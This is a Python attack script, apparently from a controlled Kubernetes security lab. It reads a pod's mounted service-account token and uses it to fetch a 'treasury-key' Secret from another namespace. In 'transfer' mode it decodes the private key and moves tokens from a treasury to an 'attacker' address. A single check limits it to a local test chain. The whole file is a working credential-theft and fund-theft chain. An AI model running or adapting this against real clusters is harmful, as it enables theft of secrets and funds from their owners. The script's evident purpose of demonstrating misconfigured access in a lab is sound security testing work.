"""Controlled web-Pod execution: mounted SA credential -> test Secret -> local chain."""

import base64
import json
import os
import ssl
import sys
import urllib.error
import urllib.request

from transfer import direct_transfer


SECRET_URL = "https://kubernetes.default.svc/api/v1/namespaces/wallet/secrets/treasury-key"
SA_DIR = "/var/run/secrets/kubernetes.io/serviceaccount"


def get_secret() -> tuple[int, dict | None]:
    token = open(f"{SA_DIR}/token").read().strip()
    ca = ssl.create_default_context(cafile=f"{SA_DIR}/ca.crt")
    request = urllib.request.Request(SECRET_URL, headers={"Authorization": f"Bearer {token}",
                                                         "Accept": "application/json"})
    try:
        with urllib.request.urlopen(request, context=ca, timeout=8) as response:
            return response.status, json.load(response)
    except urllib.error.HTTPError as exc:
        return exc.code, None


def main() -> None:
    if len(sys.argv) != 4 or sys.argv[1] not in {"probe", "transfer"}:
        raise SystemExit("Expected probe|transfer and public treasury/attacker addresses")
    if os.environ.get("KCG_RPC_URL") != "http://anvil.chain.svc.cluster.local:8545":
        raise SystemExit("Wrong RPC target")
    mode, treasury, attacker = sys.argv[1:]
    code, secret = get_secret()
    if mode == "probe":
        print(json.dumps({"secret_http_status": code, "subject": "system:serviceaccount:web:web-sa"}))
        return
    if code != 200 or not secret:
        raise SystemExit("Secret access did not succeed")
    key = base64.b64decode(secret["data"]["private_key"]).decode().strip()
    result = direct_transfer(key, os.environ["KCG_TOKEN_CONTRACT"], treasury, attacker)
    print(json.dumps({"secret_http_status": code, "wallet_api_used": False, **result}))


if __name__ == "__main__":
    main()
